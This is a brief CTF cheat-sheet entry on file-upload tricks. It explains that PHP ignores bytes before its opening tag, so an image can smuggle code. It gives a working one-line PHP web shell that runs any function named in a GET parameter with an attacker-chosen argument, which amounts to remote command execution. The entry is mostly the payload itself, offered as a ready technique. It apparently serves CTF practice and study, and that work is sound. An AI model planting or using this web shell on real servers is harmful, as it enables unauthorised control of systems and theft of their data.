# CTF Web - Upload Tricks

## Pixel webshell

**Pattern:** PHP ignores the bytes before its opening tag, so an image can carry code.

```python
payload = "<?php @$_GET[a]($_GET[b]);?>"
```
